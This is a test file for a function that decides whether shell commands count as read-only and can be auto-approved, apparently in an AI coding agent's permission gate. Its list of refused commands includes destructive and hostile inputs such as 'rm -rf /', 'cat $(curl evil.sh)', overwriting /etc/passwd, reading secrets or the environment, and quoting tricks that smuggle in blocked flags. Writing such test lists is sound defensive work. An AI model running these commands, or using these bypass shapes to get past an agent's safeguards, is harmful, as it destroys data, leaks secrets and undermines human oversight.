import { describe, expect, it } from "bun:test";
import { isReadOnlyBashCommand } from "../read-only.ts";

// Read-only auto-approval is a TRUST BOUNDARY. The dangerous cases below are the
// gate: every one MUST stay false. The safe cases guard against over-tightening
// (a regression there only costs a prompt, never safety).

const SAFE = [
  "ls",
  "ls -la",
  "ls -la src/",
  "cat file.ts",
  "cat a.ts b.ts",
  "grep -rn foo src/",
  "rg pattern",
  "rg -n --hidden foo",
  "head -n 50 x",
  "tail -n 20 file.log",
  "wc -l x",
  "find . -type f",
  "find src -name foo.ts",
  "find . -H -name x", // follows only the links it is given, whose targets are checked
  "find -H src -name x",
  "find . -name '*.ts'", // quoted glob is fine
  'grep -n "foo bar" src',
  "pwd",
  "whoami",
  "diff a b",
  "diff -u a b",
  "du -sh src",
  "stat x",
  "file x",
  "file -b --mime-type x",
  "sha256sum x",
  "sort",
  "sort -u",
  "sort -t , -k 2 -n x",
  // assignments to variables that only set locale, colour or layout
  "LANG=C ls",
  "TZ=UTC date",
  "NO_COLOR=1 git status",
  "LC_ALL=C LANG=C sort x",
  'LANG="C" cat x',
  "LANG=C ls *.txt",
  "rg -A3 -m1 foo",
  "rg -t js foo",
  "grep -C3 foo x",
  "uniq -c",
  // readers of files a list names, read without a path check of those files
  "wc --files0-from=names",
  "du --files0-from=names",
  "sha256sum -c sums.txt",
  "md5sum --check sums.txt",
  "strings @args.txt",
  "printf '%s\\n' a",
  "printf -- '-v'",
  "test -f a.txt",
  "test -n x",
  "uniq -f 1 -c",
  "date --iso-8601=seconds",
  "wc -l src/a.ts",
  "du -sh src",
  "hexdump -C x",
  "file -L x",
  "date -I",
  "sha256sum src/a.ts",
  "strings -n 8 x",
  "head -n5 x",
  "cut -d, -f1 x",
  "tail -n5 x",
  "tail -c 4 x",
  // following a file only waits for more of it
  "tail -f /var/log/x",
  "tail -F x",
  "tail -fn 5 x",
  "tail --follow=name x",
  "tail --foll x",
  "tail -f *",
  "date -d yesterday +%s",
  "du -d1 src",
  "tree -P '*.l' src",
  "ls -I'*.L' src",
  "echo hello",
  "cat x | grep y | head -5",
  "grep foo . | sort | uniq",
  "ls -la 2>&1",
  "cat x > /dev/null",
  // git inspection allowlist
  "git status",
  "git status -sb",
  "git log",
  "git log --oneline -20",
  "git log -p",
  "git diff",
  "git diff HEAD~1",
  "git show HEAD",
  "git branch",
  "git branch -a",
  "git branch -vv",
  "git tag -l",
  "git rev-parse HEAD",
  "git blame file.ts",
  "git ls-files",
  "git config --get user.name",
  "git remote",
  "git remote -v",
  "git stash list",
  "git stash show",
  "git worktree list",
  "git reflog",
  "git status | grep modified",
  'git log --format="%h %s"',
  // git: each option read with the value it takes, as git reads it
  "git log --since 2.weeks --author someone",
  "git branch --contains HEAD",
  "git branch --merged main",
  "git branch --list 'feature/*'",
  "git tag -l 'v*'",
  "git tag --sort=-v:refname",
  "git reflog -n 10",
  "git reflog show HEAD",
  "git remote show -n origin",
  "git shortlog -sn",
  "git grep -n -C 2 foo -- '*.ts'",
  "git log -n 5 --decorate",
  "git diff --stat --abbrev=7 --relative=src",
  "git status --porcelain --untracked-files=no",
  "git rev-parse --short=8 HEAD",
  "git diff --no-ext-diff HEAD~1",
  "git tag -n 3 'v*'",
  "git rev-list --count @{u}",
  // git: -<n> after any subcommand
  "git status -5",
  "git branch -5",
  "git ls-files -2",
  // git: the default remote's references
  "git ls-remote",
  "git ls-remote --tags --refs",
  // git: options of other versions, an order file
  "git diff -O order.txt",
  "git blame --no-color a.ts",
  "git describe --first-match",
  "git rev-parse --is-shallow-update",
  "git cat-file --allow-undetermined-type -t HEAD",
  // git: a lone -h prints the usage
  "git grep -h",
  // git: annotation lines list tags, positionals being patterns
  "git tag -n 5",
  "git tag -n 1 v1",
  // git: -<n> where git reads it as an option of the subcommand
  "git diff -2",
  "git diff -1 -- a.ts",
  "git blame -5 a.ts",
  "git stash show -3",
  // git: ordinary revision syntax
  "git diff @{-1}",
  "git show HEAD@{1}",
  "git stash show -p stash@{0}",
  "git show HEAD^{tree}",
  // structured data / info readers
  "jq .",
  "jq '.foo' file.json",
  "cat x | jq .",
  "jq -r .name x.json",
  "jq '.environment' x.json",
  "arch",
  "date",
  "date +%s",
  "date -u",
  "date -d yesterday",
  "date -r 1700000000", // seconds; a file it names is a read the path check sees
  "date -r src/a.ts",
  "tree",
  "tree -L 2 src",
  "tree -a src",
  // hostname prints the name with no positional / mutating flag
  "hostname",
  "hostname -f",
  "hostname --fqdn",
  "hostname -I",
  "hostname -s -d",
  // sed: print-only -n shape (file args allowed)
  "sed -n 'p' file.txt",
  "sed -n '12p' file.txt",
  "sed -n '1,20p' file.txt",
  "sed -n '1p;5p;9p' file.txt",
  "sed -nE '3,40p' file.txt",
  "sed -n -z '1p' file.txt",
  // sed: single substitution to stdout (no file args)
  "sed 's/foo/bar/'",
  "sed 's/foo/bar/g'",
  "sed -E 's/a+/b/g'",
  "sed 's/foo/bar/gI'",
  "cat x | sed 's/foo/bar/'",
  "sed -e '1,5p' -n file.txt",
  "sed -n '1p' -e '2p' file", // -e print expressions may take file args too
  // Unquoted globs are safe when EVERY pipeline stage is a glob-safe reader:
  // whatever the pattern expands to, these commands can only read it. Plan
  // mode leans on this so read-only listings flow without a prompt. Workspace
  // containment for glob operands is enforced separately by the Bash
  // read-path gate.
  "ls *.ts",
  "ls src/*",
  "ls -la src/*",
  "grep foo *",
  "cat *.json",
  "wc -l *.md",
  "head -n 5 src/*.ts",
  "cat *.json | head -5",
  "stat src/*",
  // files named in options: the read-path check reads them as operands
  "diff --from-file=/x/a b",
  "diff --to-file=/x/a b",
  "diff -X /x/list a b",
  "du --exclude-from=/x/list src",
  "du -X /x/list src",
  "egrep -f patterns.txt src",
  "find -f /x -name y",
  "find -sf /x",
  "grep --file=patterns.txt src",
  "grep -f patterns.txt src",
  "grep -r --exclude-from=/x/list foo",
  "hexdump -Cf /x/format x",
  "hexdump -f /x/format x",
  "rg -f patterns.txt src",
  "tree --gitfile=/x/ignore src",
  "tree --hintro=/x/intro -H . src",
  "tree --infofile=/x/info src",
  // walks that follow links: the read-path check looks where the links lead
  "find -L . -name x",
  "find . -follow -name x",
  "rg --follow foo",
  "rg -L foo",
  "rg -nL foo",
  "rg --fol'low' foo",
  "grep -R foo .",
  "grep -rnR foo .",
  "grep --dereference-recursive foo .",
  "egrep -R foo .",
  "ls -LR src",
  "ls --dereference -R src",
  "find -sL . -name x",
  "tree -l src",
  "tree -al src",
  "du -L src",
  "du -aL src",
  "diff -r a b",
  "diff -ru a b",
  "diff --recursive a b",
  "diff --recur a b",
  "cat ~/notes.txt", // the read-path check resolves ~ and ~/
  "ls ~",
  "grep -n 'a{1,2}' x",
];

const DANGEROUS = [
  // an assignment outside the locale, colour and layout variables can change
  // what the command runs or reads; an assignment alone runs nothing to prove
  "FOO=bar ls",
  "PAGER=cat git log -1",
  "GIT_DIR=. git status",
  "LANG=C FOO=bar ls",
  "LANG=C",
  "LANG=C rm x",
  "LANG=C jq . *",
  // flags spelled the strict way only: no value glued to its letter (a count
  // may be, for grep and rg), no abbreviation, no flag outside the reader's list
  "rg -tfish foo",
  "rg -g'*.conf' foo",
  "rg -gLICENSE foo",
  "rg -rLATER foo",
  "rg --file=patterns.txt src",
  "rg --sort path foo",
  "rg --files",
  "rg -z foo",
  "grep -eRoot src",
  "grep -e -R src", // a string value never starts with -
  "grep -rnf patterns.txt src", // a group holds only letters that take no value
  "grep --deref foo .",
  "grep --line-n foo x",
  "grep -O foo x",
  "sort -k2 -t, x",
  "sort -t, -k2 -n x",
  "sort -to x",
  "date -Iseconds",
  "date -j -f '%Y' 2024 +%s",
  // uniq filters standard input only
  "uniq input.txt",
  "uniq -f 1 x",
  "uniq -s 2 x",
  "uniq -f1",
  // any word env reads the environment, a field of that name too
  "jq .env package.json",
  // shell builtins that assign or evaluate a variable
  "printf -v PATH %s /x",
  "printf -v x 'a'",
  "test -v 'a[$(touch x)]'",
  "test -R x",
  "sha256sum --algo x", // checksums take their listed flags only
  // not proven
  "cksum x",
  "getconf PATH",
  "tty",
  "rm -rf /",
  "find . -exec rm {} ;",
  "find . -delete",
  "find . -fprintf /tmp/x %p",
  "find . -name *.ts", // unquoted glob on a flag-validated command
  'find . -"exec" rm {} +', // the shell removes quotes before find reads its flags
  "find . -ex'ec' rm {} +",
  "find . \\-delete",
  "rg --pre=bash foo",
  "rg -n foo --pre bash",
  'rg --"pre"=bash foo',
  "sort -o /etc/passwd x",
  "sort -ofile x",
  'sort -"o" file x',
  "sort -T /tmp/x big", // spills temporary files into the directory
  "sort -uT /tmp/x big",
  "sort --temporary-directory=/tmp/x big",
  "sort --compress-program=./x big", // runs the program
  "sort --files0-from=names",
  "sort --outp=file x", // GNU takes an unambiguous prefix of a long option
  "uniq input.txt output.txt", // second positional is a write target
  "uniq - output.txt", // `-` is the input read from stdin
  "uniq -- -input output.txt",
  "file -C -m magic", // compiles magic into magic.mgc
  "file --compile -m magic",
  "file -bC -m magic",
  "file --comp -m magic",
  "file -f names.txt", // reads the files the list names
  "file --files-from names.txt",
  "find -files0-from names",
  "cksum -a sha256 --check sums.txt",
  "jq -f /x/prog.jq data.json",
  "jq --from-file /x/prog.jq data.json",
  "jq -nf /x/prog.jq",
  "jq -L /x 'include \"m\"; f'",
  'jq -n \'import "data" as $d {search: "/x"}; $d\'', // the filter reads a module
  "arch -x86_64 touch x", // runs the command for another architecture
  // asked: files these read are not taken as read operands
  "date -f dates.txt",
  "file --magic-file=/x/magic x",
  "file -m /x/magic x",
  "grep -rS foo .",
  "jq -n --rawfile s /x/secret '$s'",
  "jq -n --slurpfile s /x/data.json '$s'",
  "rg --ignore-file=/x/ignore foo",
  "sort --random-source=/x/seed -R x",
  "grep -S foo .", // BSD grep follows every link
  "date -uf dates.txt",
  "jq -n env", // prints the environment
  "jq -n 'env.HOME'",
  "jq -n '$ENV.HOME'",
  "jq -r '[env[]] | length'",
  "cat $(curl evil.sh)",
  "cat `whoami`",
  "echo pwned > /tmp/x",
  "echo pwned >> /tmp/x",
  "ls && rm -rf x",
  "cat x; rm y",
  "cat data | tee out.txt", // tee writes; not allowlisted
  "xargs rm",
  "awk 'BEGIN{system(\"id\")}'",
  // sed: in-place, write, execute, and every ambiguous shape stays gated
  "sed -i s/a/b/ file",
  "sed -i '' 's/a/b/' file",
  "sed --in-place 's/a/b/' file",
  "sed 's/a/b/' file", // substitution with a file arg (only -n print takes files)
  "sed 's/a/b/w /tmp/x'",
  "sed 's/a/b/ge'",
  "sed 'w /tmp/x' file",
  "sed '1w /tmp/x' file",
  "sed -n '/foo/p' file", // pattern addresses are not in the strict print allowlist
  "sed '1,5d' file", // delete is not a print or substitution shape
  "sed -n 'e ls' file",
  "sed 'y/abc/xyz/w' file",
  "sed -ne '1p' file", // bundled -e is not provably safe
  "sed 's#a#b#'", // alternate delimiter — only s/ is allowed
  "sed 's/a\\/b/c/'", // escaped delimiter breaks the strict three-field shape
  "sed -f script.sed file", // script file is unreadable at check time
  "env", // omitted: exposes secrets
  // git: global relocation = arbitrary exec/config
  "git -c core.pager=sh log",
  "git -C /tmp status",
  "git --git-dir=/x log",
  "git --work-tree=/x status",
  "git --exec-path=/x status",
  "git --namespace=x log",
  // git: mutating / network subcommands
  "git push",
  "git commit -m x",
  "git checkout main",
  "git switch main",
  "git add .",
  "git reset --hard",
  "git clean -fd",
  "git rm file",
  "git stash", // bare stash = push (writes)
  "git stash pop",
  "git branch -d feature",
  "git branch newbranch", // bare positional = create
  "git tag v1",
  "git tag -a v1 -m x",
  "git config user.email x@x.com", // assignment, no read flag
  "git config --unset user.email",
  "git remote add origin url",
  "git remote show origin", // hits the network
  "git fetch",
  "git pull",
  "git clone https://x",
  "git init",
  "git worktree add /tmp/x",
  "git symbolic-ref HEAD refs/heads/x", // two positionals = write
  "git symbolic-ref -d HEAD",
  // git: per-invocation write/exec flags on an otherwise read-only subcommand
  "git diff --output=/tmp/x",
  "git log --ext-diff",
  "git show --textconv :file",
  "git grep --open-files-in-pager=sh foo",
  "git grep -Osh foo",
  // git: an abbreviated long option, a short-option cluster, or quoting inside a
  // word still names the blocked option
  "git grep --open-files-in-pa=sh foo",
  "git branch --set-upstream-t=origin/main",
  "git branch -uorigin/main",
  "git symbolic-ref -qd HEAD",
  "git config --list --ed",
  'git log --ext"-diff"',
  "git log --ext\\-diff",
  "git remote -v add origin url",
  // git: no option before the subcommand
  "git -p log",
  "git --no-pager status",
  "git --no-pager diff",
  "git -C sub status",
  // git: an option the subcommand's table does not hold
  "git log --help",
  "git status --help",
  "git help log",
  "git log --no-merg",
  "git log --show-signature",
  "git status --show-stash",
  "git branch --format='%(refname:short)'",
  "git config --file other.ini --get a.b",
  "git config -f other.ini --list",
  "git config --blob HEAD:x --list",
  "git config --includes --list",
  "git blame --contents other.txt a.txt",
  "git blame -S revs.txt a.txt",
  "git grep -f patterns.txt",
  "git cat-file --batch",
  "git ls-remote origin", // only the default remote
  "git ls-remote https://example.invalid/x",
  "git ls-remote -o x",
  "git ls-remote --server-option=x",
  // git: signature verification and formats named in configuration
  "git log '--format=%G?'",
  "git log '--pretty=format:%GS'",
  "git for-each-ref '--format=%(signature)'",
  "git for-each-ref '--format=%(contents:signature)'",
  "git log --pretty=custom",
  // git: a word git reads as an option is never taken as a value here
  "git diff --word-diff --output=out.txt",
  "git log --format --output=out.txt",
  "git diff -S -- --output=out.txt",
  "git branch --abbrev 5",
  // git: modes that write
  // git: subcommands and modes outside the proven set
  "git symbolic-ref --short HEAD",
  "git whatchanged",
  "git ls-tree HEAD",
  "git name-rev HEAD",
  "git show-ref",
  "git var -l",
  "git count-objects -v",
  "git cherry -v",
  "git remote get-url origin",
  "git config --list",
  "git config -l",
  "git config --get-regexp '^user'",
  "git config --get-all user.name",
  "git config --local --get user.name", // --get comes first
  // git: options outside the proven lists
  "git diff -U0",
  "git log --unified=3",
  "git diff --no-ext-diff --no-textconv HEAD~1",
  "git log -p --no-textconv",
  "git blame --no-textconv a.txt",
  "git grep --text foo",
  "git status -z",
  "git rev-parse --verify --quiet HEAD",
  "git rev-list --left-right --count HEAD",
  // git: a value glued to a short letter, or after = where the option takes none
  "git log -n5",
  "git log -Sfoo",
  "git blame -L1,5 a.txt",
  "git status -uno",
  "git status -M50",
  "git tag -n3 'v*'",
  "git log --decorate=short",
  "git diff --stat=80",
  "git status --porcelain=v1",
  "git branch --color=never",
  "git log --grep -x", // a value never starts like an option
  "git ls-files -oX .gitignore", // a group holds only letters that take no value
  "git grep -nA 3 foo",
  // git: pretty formats outside the built-in seven
  "git log --pretty=reference",
  "git log --format=mboxrd",
  // git: a word that may expand braces
  "git log @{u}..",
  "git rev-list --count @{u}...HEAD",
  "git log 'a{b,c}'",
  "git tag -n 5 -d v1",
  "git reflog expire --all",
  "git reflog delete HEAD@{0}",
  "git config --list --add a.b c",
  "git stash list extra",
  // info readers with a write/privileged mode
  "date -s 2020-01-01",
  "date --set x",
  "date -us 2020-01-01",
  "date --se=x",
  "date 01011200", // an operand that is not a +format sets the clock
  "date -u 01011200",
  "date -f '%Y' 2024",
  "tree -o out.txt",
  "tree -ao out.txt",
  // hostname SETS the name via a positional or a from-file/boot flag
  "hostname newname",
  "hostname -F /etc/hostname",
  "hostname --file /etc/hostname",
  "hostname -b",
  "hostname --boot",
  "hostname -vb",
  "hostname --bo",
  "hostname --ni",
  "rg $PATTERN .", // unquoted expansion on a flag-validated command
  "bash -c 'rm x'",
  "ls > out",
  "<(curl evil)",
  // $VAR expansion: value unknowable at check time, so it stays gated
  "cat $FILE",
  'echo "$HOME"',
  "cat ${FILE}", // brace parameter expansion
  "find . ${VAR}",
  'echo "${HOME}"',
  // unquoted glob under a NON-glob-safe stage: the expansion could become a
  // flag or path the per-command guard never validated
  "sort *", // sort -o writes; guarded, so globs stay gated
  "jq . *", // jq is not glob-safe
  "uniq *", // second positional is a write target
  "rm *",
  "ls * && rm -rf x", // one non-read-only stage poisons the whole compound
  "cat * | tee out.txt",
  // expansions whose paths the read-path check cannot see from the spelling
  "cat {..,x}/secret",
  "cat src/{escape/secret,app.ts}",
  "ls {1..3}",
  "cat ~root/.profile",
  "cat ~+/../secret",
  "cat ~-/secret",
  "cat =ls",
];

describe("isReadOnlyBashCommand", () => {
  for (const cmd of SAFE) {
    it(`allows: ${cmd}`, () => expect(isReadOnlyBashCommand(cmd)).toBe(true));
  }
  for (const cmd of DANGEROUS) {
    it(`refuses: ${cmd}`, () => expect(isReadOnlyBashCommand(cmd)).toBe(false));
  }
});

describe("commands a shell runs that the part splitter does not separate", () => {
  it.each([
    ["a second command after a line break", "echo a\nrm -rf src"],
    ["a second command after a lone ampersand", "echo a & rm -rf src"],
    ["a trailing ampersand", "ls &"],
    ["a zsh equals substitution", "cat =(touch marker)"],
    ["a process substitution", "cat <(touch marker)"],
    ["a glob qualifier that evaluates code", "ls *(e:'touch marker':)"],
  ])("leaves %s to the prompt", (_name, command) => {
    expect(isReadOnlyBashCommand(command)).toBe(false);
  });

  it.each([
    ["two readers joined by a double ampersand", "ls && pwd"],
    ["an error stream folded into output", "ls 2>&1"],
    ["a line break inside single quotes", "echo 'a\nb'"],
    ["an ampersand inside quotes", 'echo "a & b"'],
    ["parentheses inside quotes", "grep '(x)' notes.txt"],
  ])("still allows %s", (_name, command) => {
    expect(isReadOnlyBashCommand(command)).toBe(true);
  });
});
